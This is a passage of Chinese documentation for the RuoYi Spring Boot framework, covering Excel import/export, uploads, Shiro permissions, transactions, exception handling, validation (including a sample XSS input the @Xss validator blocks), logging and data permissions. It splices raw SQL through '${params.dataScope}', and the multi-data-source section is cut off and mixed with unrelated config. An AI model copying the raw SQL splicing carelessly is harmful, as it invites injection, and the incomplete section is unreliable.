headerColor | Enum | IndexedColors.WHITE | 导出列头字体颜色IndexedColors.XXXX
backgroundColor | Enum | IndexedColors.WHITE | 导出单元格背景色IndexedColors.XXXX
color | Enum | IndexedColors.BLACK | 导出单元格字体颜色IndexedColors.XXXX
targetAttr | String | 空 | 另一个类中的属性名称,支持多级获取,以小数点隔开
isStatistics | boolean | false | 是否自动统计数据,在最后追加一行统计数据总和
type | Enum | Type.ALL | 字段类型（0：导出导入；1：仅导出；2：仅导入）
align | Enum | HorizontalAlignment.CENTER | 导出对齐方式HorizontalAlignment.XXXX
handler | Class | ExcelHandlerAdapter.class | 自定义数据处理器
args | String[] | {} | 自定义数据处理器参数

### 导出实现流程

1、前端调用封装好的方法`$.table.init`，传入后台`exportUrl`

 var options = {
 	exportUrl: prefix + "/export",
 	columns: [{
 		field: 'id',
 		title: '主键'
 	},
 	{
 		field: 'name',
 		title: '名称'
 	}]
 };
 $.table.init(options);

2、添加导出按钮事件

 <a class="btn btn-warning" onclick="$.table.exportExcel()">
 	<i class="fa fa-download"></i> 导出
 </a>

3、在实体变量上添加`@Excel`注解

 @Excel(name = "用户序号", prompt = "用户编号")
 private Long userId;

 @Excel(name = "用户名称")
 private String userName;

 @Excel(name = "用户性别", readConverterExp = "0=男,1=女,2=未知")
 private String sex;

 @Excel(name = "用户头像", cellType = ColumnType.IMAGE)
 private String avatar;

 @Excel(name = "帐号状态", dictType = "sys_normal_disable")
 private String status;

 @Excel(name = "最后登陆时间", width = 30, dateFormat = "yyyy-MM-dd HH:mm:ss")
 private Date loginDate;

4、在`Controller`添加导出方法

 @PostMapping("/export")
 @ResponseBody
 public AjaxResult export(User user)
 {
 	List<User> list = userService.selectUserList(user);
 	ExcelUtil<User> util = new ExcelUtil<User>(User.class);
 	return util.exportExcel(list, "用户数据");
 }

提示

导出默认流程是先创建一个临时文件，等待前端请求下载结束后马上删除这个临时文件。如遇到迅雷这种二次请求下载应用可能会导致文件已经被删除，我们也可以改成流的形式返回给前端。 参考实现 - [如何解决导出使用下载插件出现异常](../other/faq.html#如何解决导出使用下载插件出现异常)

### 导入实现流程

1、前端调用封装好的方法`$.table.init`，传入后台`importUrl`。

 var options = {
 	importUrl: prefix + "/importData",
 	columns: [{
 		field: 'id',
 		title: '主键'
 	},
 	{
 		field: 'name',
 		title: '名称'
 	}]
 };
 $.table.init(options);

2、添加导入按钮事件

 <a class="btn btn-info" onclick="$.table.importExcel()">
 	<i class="fa fa-upload"></i> 导入
 </a>

3、添加导入前端代码，`form`默认`id`为`importForm`，也可指定`importExcel(id)`

 <script id="importTpl" type="text/template">
 <form enctype="multipart/form-data" class="mt20 mb10">
 	<div class="col-xs-offset-1">
 		<input type="file" id="file" name="file"/>
 		<div class="mt10 pt5">
 			<input type="checkbox" id="updateSupport" name="updateSupport" title="如果登录账户已经存在，更新这条数据。"> 是否更新已经存在的用户数据
 			 &nbsp;	<a onclick="$.table.importTemplate()" class="btn btn-default btn-xs"><i class="fa fa-file-excel-o"></i> 下载模板</a>
 		</div>
 		<font color="red" class="pull-left mt10">
 			提示：仅允许导入“xls”或“xlsx”格式文件！
 		</font>
 	</div>
 </form>
 </script>

4、在实体变量上添加`@Excel`注解，默认为导出导入，也可以单独设置仅导入`Type.IMPORT`

 @Excel(name = "用户序号")
 private Long id;

 @Excel(name = "部门编号", type = Type.IMPORT)
 private Long deptId;

 @Excel(name = "用户名称")
 private String userName;

 /** 导出部门多个对象 */
 @Excels({
 	@Excel(name = "部门名称", targetAttr = "deptName", type = Type.EXPORT),
 	@Excel(name = "部门负责人", targetAttr = "leader", type = Type.EXPORT)
 })
 private SysDept dept;

 /** 导出部门单个对象 */
 @Excel(name = "部门名称", targetAttr = "deptName", type = Type.EXPORT)
 private SysDept dept;

5、在`Controller`添加导入方法，`updateSupport`属性为是否存在则覆盖（可选）

 @PostMapping("/importData")
 @ResponseBody
 public AjaxResult importData(MultipartFile file, boolean updateSupport) throws Exception
 {
 	ExcelUtil<SysUser> util = new ExcelUtil<SysUser>(SysUser.class);
 	List<SysUser> userList = util.importExcel(file.getInputStream());
 	String operName = ShiroUtils.getSysUser().getLoginName();
 	String message = userService.importUser(userList, updateSupport, operName);
 	return AjaxResult.success(message);
 }

提示

也可以直接到main运行此方法测试。

 InputStream is = new FileInputStream(new File("D:\\test.xlsx"));
 ExcelUtil<Entity> util = new ExcelUtil<Entity>(Entity.class);
 List<Entity> userList = util.importExcel(is);

### 自定义标题信息

有时候我们希望导出表格包含标题信息，我们可以这样做。

**导出用户管理表格新增标题（用户列表）**

 public AjaxResult export(SysUser user)
 {
 	List<SysUser> list = userService.selectUserList(user);
 	ExcelUtil<SysUser> util = new ExcelUtil<SysUser>(SysUser.class);
 	return util.exportExcel(list, "用户数据", "用户列表");
 }

**导入表格包含标题处理方式，其中`1`表示标题占用行数，根据实际情况填写。**

 public AjaxResult importData(MultipartFile file, boolean updateSupport) throws Exception
 {
 	ExcelUtil<SysUser> util = new ExcelUtil<SysUser>(SysUser.class);
 	List<SysUser> userList = util.importExcel(file.getInputStream(), 1);
 	String operName = SecurityUtils.getUsername();
 	String message = userService.importUser(userList, updateSupport, operName);
 	return AjaxResult.success(message);
 }

### 自定义数据处理器

有时候我们希望数据展现为一个特殊的格式，或者需要对数据进行其它处理。`Excel`注解提供了自定义数据处理器以满足各种业务场景。而实现一个数据处理器也是非常简单的。如下：

1、在实体类用`Excel`注解`handler`属性指定自定义的数据处理器

 public class User extends BaseEntity
 {
 @Excel(name = "用户名称", handler = MyDataHandler.class, args = { "aaa", "bbb" })
 private String userName;
 }

2、编写数据处理器`MyDataHandler`继承`ExcelHandlerAdapter`，返回值为处理后的值。

 public class MyDataHandler implements ExcelHandlerAdapter
 {
 @Override
 public Object format(Object value, String[] args)
 {
 // value 为单元格数据值
 		// args 为excel注解args参数组
 		return value;
 }
 }

### 自定义隐藏属性列

有时候我们希望对列信息根据业务去动态显示，那么我们可以进行如下处理。

示例：对用户进行条件判断，符合条件则隐藏属性。导出的文件则不会显示此列信息。

 @PostMapping("/export")
 public void export(HttpServletResponse response, SysUser user)
 {
 	List<SysUser> list = userService.selectUserList(user);
 	ExcelUtil<SysUser> util = new ExcelUtil<SysUser>(SysUser.class);
 	if (条件A) {
 	 // 不显示用户ID（单个）
 	 util.hideColumn("userId");
 	} else if (条件B) {
 	 // 不显示用户名称、用户手机（多个）
 	 util.hideColumn("userId", "phonenumber");
 	}
 	util.exportExcel(response, list, "用户数据");
 }

## 上传下载

首先创建一张上传文件的表，例如：

 drop table if exists sys_file_info;
 create table sys_file_info (
 file_id int(11) not null auto_increment comment '文件id',
 file_name varchar(50) default '' comment '文件名称',
 file_path varchar(255) default '' comment '文件路径',
 primary key (file_id)
 ) engine=innodb auto_increment=1 default charset=utf8 comment = '文件信息表';

### 上传实现流程

1、代码生成`sys_file_info`表相关代码并复制到对应目录。

2、参考示例修改代码。

 <input id="filePath" name="filePath" class="form-control" type="file">

 function submitHandler() {
 	if ($.validate.form()) {
 		uploadFile();
 	}
 }

 function uploadFile() {
 	var formData = new FormData();
 	if ($('#filePath')[0].files[0] == null) {
 		$.modal.alertWarning("请先选择文件路径");
 		return false;
 	}
 	formData.append('fileName', $("#fileName").val());
 	formData.append('file', $('#filePath')[0].files[0]);
 	$.ajax({
 		url: prefix + "/add",
 		type: 'post',
 		cache: false,
 		data: formData,
 		processData: false,
 		contentType: false,
 		dataType: "json",
 		success: function(result) {
 			$.operate.successCallback(result);
 		}
 	});
 }

3、在`FileInfoController`添加对应上传方法

 @PostMapping("/add")
 @ResponseBody
 public AjaxResult addSave(@RequestParam("file") MultipartFile file, FileInfo fileInfo) throws IOException
 {
 	// 上传文件路径
 	String filePath = RuoYiConfig.getUploadPath();
 	// 上传并返回新文件名称
 	String fileName = FileUploadUtils.upload(filePath, file);
 	fileInfo.setFilePath(fileName);
 	return toAjax(fileInfoService.insertFileInfo(fileInfo));
 }

4、上传成功后需要预览可以对该属性格式化处理

 {
 	field : 'filePath',
 	title: '文件预览',
 	formatter: function(value, row, index) {
 		return $.table.imageView(value);
 	}
 },

如需对文件格式控制，设置`application.yml`中的`multipart`属性

## 权限注解

`Shiro`注解权限控制

 * `@RequiresAuthentication`使用该注解标注的类，实例，方法在访问或调用时，当前Subject必须在当前session中已经过认证。
 * `@RequiresGuest`使用该注解标注的类，实例，方法在访问或调用时，当前Subject可以是gust身份，不需要经过认证或者在原先的session中存在记录。
 * `@RequiresPermissions`当前Subject需要拥有某些特定的权限时，才能执行被该注解标注的方法。如果当前Subject不具有这样的权限，则方法不会被执行。
 * `@RequiresRoles`当前Subject必须拥有所有指定的角色时，才能访问被该注解标注的方法。如果当天Subject不同时拥有所有指定角色，则方法不会执行还会抛出AuthorizationException异常。
 * `@RequiresUser`当前Subject必须是应用的用户，才能访问或调用被该注解标注的类，实例，方法。

### @RequiresRoles

`@RequiresRoles`注解用于配置接口要求用户拥有某（些）角色才可访问，它拥有两个参数

参数 | 类型 | 描述
---|---|---
value | String[] | 角色列表
logical | Logical | 角色之间的判断关系，默认为Logical.AND

示例1: 以下代码表示必须拥有`admin`角色才可访问

 @RequiresRoles("admin")
 public AjaxResult save(...)
 {
 return AjaxResult.success(...);
 }

示例2: 以下代码表示必须拥有`admin`和`common`角色才可访问

 @RequiresRoles({"admin", "common"})
 public AjaxResult save(...)
 {
 return AjaxResult.success(...);
 }

示例3: 以下代码表示需要拥有`admin`或`common`角色才可访问

 @RequiresRoles(value = {"admin", "common"}, logical = Logical.OR)
 public AjaxResult save(...)
 {
 return AjaxResult.success(...);
 }

### @RequiresPermissions

`@RequiresPermissions`注解用于配置接口要求用户拥有某（些）权限才可访问，它拥有两个参数

参数 | 类型 | 描述
---|---|---
value | String[] | 权限列表
logical | Logical | 权限之间的判断关系，默认为Logical.AND

示例1: 以下代码表示必须拥有`system:user:add`权限才可访问

 @RequiresPermissions("system:user:add")
 public AjaxResult save(...)
 {
 return AjaxResult.success(...);
 }

示例2: 以下代码表示必须拥有`system:user:add`和`system:user:update`权限才可访问

 @RequiresPermissions({"system:user:add", "system:user:update"})
 public AjaxResult save(...)
 {
 return AjaxResult.success(...);
 }

示例3: 以下代码表示需要拥有`system:user:add`或`system:user:update`角色才可访问

 @RequiresPermissions(value = {"system:user:add", "system:user:update"}, logical = Logical.OR)
 public AjaxResult save(...)
 {
 return AjaxResult.success(...);
 }

提示

Shiro的认证注解处理是有内定的处理顺序的，如果有个多个注解的话，前面的通过了会继续检查后面的，若不通过则直接返回，处理顺序依次为（与实际声明顺序无关） RequiresRoles、RequiresPermissions、RequiresAuthentication、RequiresUser、RequiresGuest。
例如：你同时声明了`RequiresRoles`和`RequiresPermissions`，那就要求拥有此角色的同时还得拥有相应的权限。

## 事务管理

新建的`Spring Boot`项目中，一般都会引用`spring-boot-starter`或者`spring-boot-starter-web`，而这两个起步依赖中都已经包含了对于`spring-boot-starter-jdbc`或`spring-boot-starter-data-jpa`的依赖。 当我们使用了这两个依赖的时候，框架会自动默认分别注入`DataSourceTransactionManager`或`JpaTransactionManager`。 所以我们不需要任何额外配置就可以用`@Transactional`注解进行事务的使用。

提示

@Transactional注解只能应用到public可见度的方法上，可以被应用于接口定义和接口方法，方法会覆盖类上面声明的事务。

例如用户新增需要插入用户表、用户与岗位关联表、用户与角色关联表，如果插入成功，那么一起成功，如果中间有一条出现异常，那么回滚之前的所有操作， 这样可以防止出现脏数据，就可以使用事务让它实现回退。
做法非常简单，我们只需要在方法或类添加`@Transactional`注解即可。

 @Transactional
 public int insertUser(User user)
 {
 	// 新增用户信息
 	int rows = userMapper.insertUser(user);
 	// 新增用户岗位关联
 	insertUserPost(user);
 	// 新增用户与角色管理
 	insertUserRole(user);
 	return rows;
 }

 * 常见坑点1：遇到检查异常时，事务开启，也无法回滚。 例如下面这段代码，用户依旧增加成功，并没有因为后面遇到检查异常而回滚！！

 @Transactional
 public int insertUser(User user) throws Exception
 {
 	// 新增用户信息
 	int rows = userMapper.insertUser(user);
 	// 新增用户岗位关联
 	insertUserPost(user);
 	// 新增用户与角色管理
 	insertUserRole(user);
 	// 模拟抛出SQLException异常
 	boolean flag = true;
 	if (flag)
 	{
 		throw new SQLException("发生异常了..");
 	}
 	return rows;
 }

原因分析：因为`Spring`的默认的事务规则是遇到运行异常`（RuntimeException）`和程序错误`（Error）`才会回滚。如果想针对检查异常进行事务回滚，可以在`@Transactional`注解里使用 `rollbackFor`属性明确指定异常。
例如下面这样，就可以正常回滚：

 @Transactional(rollbackFor = Exception.class)
 public int insertUser(User user) throws Exception
 {
 	// 新增用户信息
 	int rows = userMapper.insertUser(user);
 	// 新增用户岗位关联
 	insertUserPost(user);
 	// 新增用户与角色管理
 	insertUserRole(user);
 	// 模拟抛出SQLException异常
 	boolean flag = true;
 	if (flag)
 	{
 		throw new SQLException("发生异常了..");
 	}
 	return rows;
 }

 * 常见坑点2： 在业务层捕捉异常后，发现事务不生效。 这是许多新手都会犯的一个错误，在业务层手工捕捉并处理了异常，你都把异常“吃”掉了，`Spring`自然不知道这里有错，更不会主动去回滚数据。
例如：下面这段代码直接导致用户新增的事务回滚没有生效。

 @Transactional
 public int insertUser(User user) throws Exception
 {
 	// 新增用户信息
 	int rows = userMapper.insertUser(user);
 	// 新增用户岗位关联
 	insertUserPost(user);
 	// 新增用户与角色管理
 	insertUserRole(user);
 	// 模拟抛出SQLException异常
 	boolean flag = true;
 	if (flag)
 	{
 		try
 		{
 			// 谨慎：尽量不要在业务层捕捉异常并处理
 			throw new SQLException("发生异常了..");
 		}
 		catch (Exception e)
 		{
 			e.printStackTrace();
 		}
 	}
 	return rows;
 }

推荐做法：在业务层统一抛出异常，然后在控制层统一处理。

 @Transactional
 public int insertUser(User user) throws Exception
 {
 	// 新增用户信息
 	int rows = userMapper.insertUser(user);
 	// 新增用户岗位关联
 	insertUserPost(user);
 	// 新增用户与角色管理
 	insertUserRole(user);
 	// 模拟抛出SQLException异常
 	boolean flag = true;
 	if (flag)
 	{
 		throw new RuntimeException("发生异常了..");
 	}
 	return rows;
 }

`Transactional`注解的常用属性表：

属性 | 说明
---|---
propagation | 事务的传播行为，默认值为 REQUIRED。
isolation | 事务的隔离度，默认值采用 DEFAULT
timeout | 事务的超时时间，默认值为-1，不超时。如果设置了超时时间(单位秒)，那么如果超过该时间限制了但事务还没有完成，则自动回滚事务。
read-only | 指定事务是否为只读事务，默认值为 false；为了忽略那些不需要事务的方法，比如读取数据，可以设置 read-only 为 true。
rollbackFor | 用于指定能够触发事务回滚的异常类型，如果有多个异常类型需要指定，各类型之间可以通过逗号分隔。{xxx1.class, xxx2.class,……}
noRollbackFor | 抛出 no-rollback-for 指定的异常类型，不回滚事务。{xxx1.class, xxx2.class,……}
.... |

提示

事务的传播机制是指如果在开始当前事务之前，一个事务上下文已经存在，此时有若干选项可以指定一个事务性方法的执行行为。 即:在执行一个@Transactinal注解标注的方法时，开启了事务；当该方法还在执行中时，另一个人也触发了该方法；那么此时怎么算事务呢，这时就可以通过事务的传播机制来指定处理方式。

`TransactionDefinition`传播行为的常量：

常量 | 含义
---|---
TransactionDefinition.PROPAGATION_REQUIRED | 如果当前存在事务，则加入该事务；如果当前没有事务，则创建一个新的事务。这是默认值。
TransactionDefinition.PROPAGATION_REQUIRES_NEW | 创建一个新的事务，如果当前存在事务，则把当前事务挂起。
TransactionDefinition.PROPAGATION_SUPPORTS | 如果当前存在事务，则加入该事务；如果当前没有事务，则以非事务的方式继续运行。
TransactionDefinition.PROPAGATION_NOT_SUPPORTED | 以非事务方式运行，如果当前存在事务，则把当前事务挂起。
TransactionDefinition.PROPAGATION_NEVER | 以非事务方式运行，如果当前存在事务，则抛出异常。
TransactionDefinition.PROPAGATION_MANDATORY | 如果当前存在事务，则加入该事务；如果当前没有事务，则抛出异常。
TransactionDefinition.PROPAGATION_NESTED | 如果当前存在事务，则创建一个事务作为当前事务的嵌套事务来运行；如果当前没有事务，则该取值等价于TransactionDefinition.PROPAGATION_REQUIRED。

## 异常处理

通常一个`web`框架中，有大量需要处理的异常。比如业务异常，权限不足等等。前端通过弹出提示信息的方式告诉用户出了什么错误。 通常情况下我们用`try.....catch....`对异常进行捕捉处理，但是在实际项目中对业务模块进行异常捕捉，会造成代码重复和繁杂， 我们希望代码中只有业务相关的操作，所有的异常我们单独设立一个类来处理它。全局异常就是对框架所有异常进行统一管理。 我们在可能发生异常的方法里`throw`抛给控制器。然后由全局异常处理器对异常进行统一处理。 如此，我们的`Controller`中的方法就可以很简洁了。

所谓全局异常处理器就是使用`@ControllerAdvice`注解。示例如下：

1、统一返回实体定义

 package com.ruoyi.common.core.domain;

 import java.util.HashMap;

 /**
 * 操作消息提醒
 *
 * @author ruoyi
 */
 public class AjaxResult extends HashMap<String, Object>
 {
 private static final long serialVersionUID = 1L;

 /**
 * 返回错误消息
 *
 * @param code 错误码
 * @param msg 内容
 * @return 错误消息
 */
 public static AjaxResult error(String msg)
 {
 AjaxResult json = new AjaxResult();
 json.put("msg", msg);
 json.put("code", 500);
 return json;
 }

 /**
 * 返回成功消息
 *
 * @param msg 内容
 * @return 成功消息
 */
 public static AjaxResult success(String msg)
 {
 AjaxResult json = new AjaxResult();
 json.put("msg", msg);
 json.put("code", 0);
 return json;
 }
 }

2、定义登录异常定义

 package com.ruoyi.common.exception;

 /**
 * 登录异常
 *
 * @author ruoyi
 */
 public class LoginException extends RuntimeException
 {
 private static final long serialVersionUID = 1L;

 protected final String message;

 public LoginException(String message)
 {
 this.message = message;
 }

 @Override
 public String getMessage()
 {
 return message;
 }
 }

3、基于`@ControllerAdvice`注解的`Controller`层的全局异常统一处理

 package com.ruoyi.framework.web.exception;

 import org.slf4j.Logger;
 import org.slf4j.LoggerFactory;
 import org.springframework.web.bind.annotation.ExceptionHandler;
 import org.springframework.web.bind.annotation.RestControllerAdvice;
 import com.ruoyi.common.core.domain.AjaxResult;
 import com.ruoyi.common.exception.LoginException;

 /**
 * 全局异常处理器
 *
 * @author ruoyi
 */
 @RestControllerAdvice
 public class GlobalExceptionHandler
 {
 private static final Logger log = LoggerFactory.getLogger(GlobalExceptionHandler.class);

 	/**
 * 登录异常
 */
 @ExceptionHandler(LoginException.class)
 public AjaxResult loginException(LoginException e)
 {
 log.error(e.getMessage(), e);
 return AjaxResult.error(e.getMessage());
 }
 }

4、测试访问请求

 @Controller
 public class SysIndexController
 {
 /**
 * 首页方法
 */
 @GetMapping("/index")
 public String index(ModelMap mmap)
 {
 /**
 * 模拟用户未登录，抛出业务逻辑异常
 */
 SysUser user = ShiroUtils.getSysUser();
 if (StringUtils.isNull(user))
 		{
 throw new LoginException("用户未登录，无法访问请求。");
 }
 		mmap.put("user", user);
 return "index";
 }
 }

根据上面代码含义，当我们未登录访问`/index`时就会发生`LoginException`业务逻辑异常，按照我们之前的全局异常配置以及统一返回实体实例化，访问后会出现`AjaxResult`格式`JSON`数据， 下面我们运行项目访问查看效果。
界面输出内容如下所示：

 {
 "msg": "用户未登录，无法访问请求。",
 "code": 500
 }

对于一些特殊情况，如接口需要返回`json`，页面请求返回`html`可以使用如下方法：

 @ExceptionHandler(LoginException.class)
 public Object loginException(HttpServletRequest request, LoginException e)
 {
 	log.error(e.getMessage(), e);

 	if (ServletUtils.isAjaxRequest(request))
 	{
 		return AjaxResult.error(e.getMessage());
 	}
 	else
 	{
 		return new ModelAndView("/error/500");
 	}
 }

若依系统的全局异常处理器`GlobalExceptionHandler`
注意：如果全部异常处理返回`json`，那么可以使用`@RestControllerAdvice`代替`@ControllerAdvice`，这样在方法上就可以不需要添加`@ResponseBody`。

无法捕获异常？

如果您的异常无法捕获，您可以从以下几个方面着手检查

异常是否已被处理，即抛出异常后被catch，打印了日志或抛出了其它异常 异常是否非Controller抛出，即在拦截器或过滤器中出现的异常

## 参数验证

`spring boot`中可以用`@Validated`来校验数据，如果数据异常则会统一抛出异常，方便异常中心统一处理。

### 注解参数说明

注解名称 | 功能
---|---
@Xss | 检查该字段是否存在跨站脚本工具
@Null | 检查该字段为空
@NotNull | 不能为null
@NotBlank | 不能为空，常用于检查空字符串
@NotEmpty | 不能为空，多用于检测list是否size是0
@Max | 该字段的值只能小于或等于该值
@Min | 该字段的值只能大于或等于该值
@Past | 检查该字段的日期是在过去
@Future | 检查该字段的日期是否是属于将来的日期
@Email | 检查是否是一个有效的email地址
@Pattern(regex=,flag=) | 被注释的元素必须符合指定的正则表达式
@Range(min=,max=,message=) | 被注释的元素必须在合适的范围内
@Size(min=, max=) | 检查该字段的size是否在min和max之间，可以是字符串、数组、集合、Map等
@Length(min=,max=) | 检查所属的字段的长度是否在min和max之间,只能用于字符串
@AssertTrue | 用于boolean字段，该字段只能为true
@AssertFalse | 该字段的值只能为false

### 数据校验使用

1、基础使用 因为`spring boot`已经引入了基础包，所以直接使用就可以了。首先在`controller`上声明`@Validated`需要对数据进行校验。

 public AjaxResult add(@Validated @RequestBody SysUser user)
 {
 .....
 }

2、然后在对应字段`Get方法`加上参数校验注解，如果不符合验证要求，则会以`message`的信息为准，返回给前端。

 @Size(min = 0, max = 30, message = "用户昵称长度不能超过30个字符")
 public String getNickName()
 {
 	return nickName;
 }

 @NotBlank(message = "用户账号不能为空")
 @Size(min = 0, max = 30, message = "用户账号长度不能超过30个字符")
 public String getUserName()
 {
 	return userName;
 }

 @Email(message = "邮箱格式不正确")
 @Size(min = 0, max = 50, message = "邮箱长度不能超过50个字符")
 public String getEmail()
 {
 	return email;
 }

 @Size(min = 0, max = 11, message = "手机号码长度不能超过11个字符")
 public String getPhonenumber()
 {
 	return phonenumber;
 }

也可以直接放在字段上面声明。

 @Size(min = 0, max = 30, message = "用户昵称长度不能超过30个字符")
 private String nickName;

### 自定义注解校验

使用原生的`@Validated`进行参数校验时，都是特定的注解去校验（例如字段长度、大小、不为空等），我们也可以用自定义的注解去进行校验，例如项目中的`@Xss`注解。

1、新增`Xss`注解，设置自定义校验器`XssValidator.class`

 /**
 * 自定义xss校验注解
 *
 * @author ruoyi
 */
 @Retention(RetentionPolicy.RUNTIME)
 @Target(value = { ElementType.METHOD, ElementType.FIELD, ElementType.CONSTRUCTOR, ElementType.PARAMETER })
 @Constraint(validatedBy = { XssValidator.class })
 public @interface Xss
 {
 String message()

 default "不允许任何脚本运行";

 Class<?>[] groups() default {};

 Class<? extends Payload>[] payload() default {};
 }

2、自定义`Xss`校验器，实现`ConstraintValidator`接口。

 /**
 * 自定义xss校验注解实现
 *
 * @author ruoyi
 */
 public class XssValidator implements ConstraintValidator<Xss, String>
 {
 private final String HTML_PATTERN = "<(\\S*?)[^>]*>.*?|<.*? />";

 @Override
 public boolean isValid(String value, ConstraintValidatorContext constraintValidatorContext)
 {
 return !containsHtml(value);
 }

 public boolean containsHtml(String value)
 {
 Pattern pattern = Pattern.compile(HTML_PATTERN);
 Matcher matcher = pattern.matcher(value);
 return matcher.matches();
 }
 }

3、实体类使用自定义的`@Xss`注解

 @Xss(message = "登录账号不能包含脚本字符")
 @NotBlank(message = "登录账号不能为空")
 @Size(min = 0, max = 30, message = "登录账号长度不能超过30个字符")
 public String getLoginName()
 {
 	return loginName;
 }

此时在去保存会进行验证，如果不符合规则的字符（例如`<script>alert(1);</script>`）会提示`登录账号不能包含脚本字符`，代表限制成功。

如果是在方法里面校验整个实体，参考示例。

 @Autowired
 protected Validator validator;

 public void importUser(SysUser user)
 {
 BeanValidators.validateWithException(validator, user);
 }

### 自定义分组校验

有时候我们为了在使用实体类的情况下更好的区分出新增、修改和其他操作验证的不同，可以通过`groups`属性设置。使用方式如下

**新增类接口，用于标识出不同的操作类型**

 public interface Add
 {
 }

 public interface Edit
 {
 }

**Controller.java**

 // 新增
 public AjaxResult addSave(@Validated(Add.class) @RequestBody Xxxx xxxx)
 {
 return success(xxxx);
 }

 // 编辑
 public AjaxResult editSave(@Validated(Edit.class) @RequestBody Xxxx xxxx)
 {
 return success(xxxx);
 }

**Model.java**

 // 仅在新增时验证
 @NotNull(message = "不能为空", groups = {Add.class})
 private String xxxx;

 // 在新增和修改时验证
 @NotBlank(message = "不能为空", groups = {Add.class, Edit.class})
 private String xxxx;

提示

如果你有更多操作类型，也可以自定义类统一管理，使用方式就变成了`Type.Add`、`Type.Edit`、`Type.Xxxx`等。

 package com.eva.core.constants;

 /**
 * 操作类型
 */
 public interface Type
 {
 interface Add {}

 interface Edit {}

 interface Xxxx {}
 }

## 系统日志

在实际开发中，对于某些关键业务，我们通常需要记录该操作的内容，一个操作调一次记录方法，每次还得去收集参数等等，会造成大量代码重复。 我们希望代码中只有业务相关的操作，在项目中使用注解来完成此项功能。

在需要被记录日志的`controller`方法上添加`@Log`注解，使用方法如下：

 @Log(title = "用户管理", businessType = BusinessType.INSERT)
 public AjaxResult addSave(...)
 {
 return success(...);
 }

### 注解参数说明

参数 | 类型 | 默认值 | 描述
---|---|---|---
title | String | 空 | 操作模块
businessType | BusinessType | OTHER | 操作功能（`OTHER`其他、`INSERT`新增、`UPDATE`修改、`DELETE`删除、`GRANT`授权、`EXPORT`导出、`IMPORT`导入、`FORCE`强退、`GENCODE`生成代码、`CLEAN`清空数据）
operatorType | OperatorType | MANAGE | 操作人类别（`OTHER`其他、`MANAGE`后台用户、`MOBILE`手机端用户）
isSaveRequestData | boolean | true | 是否保存请求的参数
isSaveResponseData | boolean | true | 是否保存响应的参数

### 自定义操作功能

1、在`BusinessType`中新增业务操作类型如:

 /**
 * 测试
 */
 TEST,

2、在`sys_dict_data`字典数据表中初始化操作业务类型

 insert into sys_dict_data values(25, 10, '测试', '10', 'sys_oper_type', '', 'primary', 'N', '0', 'admin', '2018-03-16 11-33-00', 'ry', '2018-03-16 11-33-00', '测试操作');

3、在`Controller`中使用注解

 @Log(title = "测试标题", businessType = BusinessType.TEST)
 public AjaxResult test(...)
 {
 return success(...);
 }

操作日志记录逻辑实现代码[LogAspect.java](https://gitee.com/y_project/RuoYi/blob/master/ruoyi-framework/src/main/java/com/ruoyi/framework/aspectj/LogAspect.java)
登录系统（系统管理-操作日志）可以查询操作日志列表和详细信息。

## 数据权限

在实际开发中，需要设置用户只能查看哪些部门的数据，这种情况一般称为数据权限。
例如对于销售，财务的数据，它们是非常敏感的，因此要求对数据权限进行控制， 对于基于集团性的应用系统而言，就更多需要控制好各自公司的数据了。如设置只能看本公司、或者本部门的数据，对于特殊的领导，可能需要跨部门的数据， 因此程序不能硬编码那个领导该访问哪些数据，需要进行后台的权限和数据权限的控制。

提示

默认系统管理员`admin`拥有所有数据权限`（userId=1）`，默认角色拥有所有数据权限（如不需要数据权限不用设置数据权限操作）

### 注解参数说明

参数 | 类型 | 默认值 | 描述
---|---|---|---
deptAlias | String | 空 | 部门表的别名
userAlias | String | 空 | 用户表的别名

### 数据权限使用

1、在（系统管理-角色管理）设置需要数据权限的角色 目前支持以下几种权限

 * 全部数据权限
 * 自定数据权限
 * 部门数据权限
 * 部门及以下数据权限
 * 仅本人数据权限

2、在需要数据权限控制方法上添加`@DataScope`注解，其中`d`和`u`用来表示表的别名

**部门数据权限注解**

 @DataScope(deptAlias = "d")
 public List<...> select(...)
 {
 return mapper.select(...);
 }

**部门及用户权限注解**

 @DataScope(deptAlias = "d", userAlias = "u")
 public List<...> select(...)
 {
 return mapper.select(...);
 }

3、在`mybatis`查询底部标签添加数据范围过滤

 <select id="select" parameterType="..." resultMap="...Result">
 <include refid="select...Vo"/>

 ${params.dataScope}
 </select>

例如：用户管理（未过滤数据权限的情况）：

 select u.user_id, u.dept_id, u.login_name, u.user_name, u.email
 	, u.phonenumber, u.password, u.sex, u.avatar, u.salt
 	, u.status, u.del_flag, u.login_ip, u.login_date, u.create_by
 	, u.create_time, u.remark, d.dept_name
 from sys_user u
 	left join sys_dept d on u.dept_id = d.dept_id
 where u.del_flag = '0'

例如：用户管理（已过滤数据权限的情况）：

 select u.user_id, u.dept_id, u.login_name, u.user_name, u.email
 	, u.phonenumber, u.password, u.sex, u.avatar, u.salt
 	, u.status, u.del_flag, u.login_ip, u.login_date, u.create_by
 	, u.create_time, u.remark, d.dept_name
 from sys_user u
 	left join sys_dept d on u.dept_id = d.dept_id
 where u.del_flag = '0'
 	and u.dept_id in (
 		select dept_id
 		from sys_role_dept
 		where role_id = 2
 	)

结果很明显，我们多了如下语句。通过角色部门表`（sys_role_dept）`完成了数据权限过滤

 and u.dept_id in (
 	select dept_id
 	from sys_role_dept
 	where role_id = 2
 )

逻辑实现代码 `com.ruoyi.framework.aspectj.DataScopeAspect`

提示

仅实体继承`BaseEntity`才会进行处理，`SQL`语句会存放到`BaseEntity`对象中的`params`属性中，然后在`xml`中通过`${params.dataScope}`获取拼接后的语句。

## 多数据源

在实际开发中，经常可能遇到在一个应用中可能需要访问多个数据库的情况，在项目中使用注解来完成此项功能。

在需要被切换数据源的`Service`或`Mapper`方法上添加`@DataSource`注解，使用方法如下：

 @DataSource(value = DataSourceType.MASTER)
 public List<...> select(...)
 {
 return mapper.select(...);
 }

其中`value`用来表示数据源名称，除`MASTER`和`SLAVE`其他均需要进行配置。

### 注解参数说明

参数 | 类型 | 默认值 | 描述
---|---|---|---
value | DataSourceType | DataSourceType.MASTER | 主库

### 多数据源使用

1、在`application-druid.yml`配置从库数据源

# 开发者姓名，生成到类注释上

 author: ruoyi

## 定时任务

在实际项目开发中Web应用有一类不可缺少的，那就是定时任务。 定时任务的场景可以说非常广泛，比如某些视频网站，购买会员后，每天会给会员送成长值，每月会给会员送一些电影券； 比如在保证最终一致性的场景中，往往利用定时任务调度进行一些比对工作；比如一些定时需要生成的报表、邮件；比如一些需要定时清理数据的任务等。 所以我们提供方便友好的web界面，实现动态管理任务，可以达到动态控制定时任务启动、暂停、重启、删除、添加、修改等操作，极大地方便了开发过程。

提示

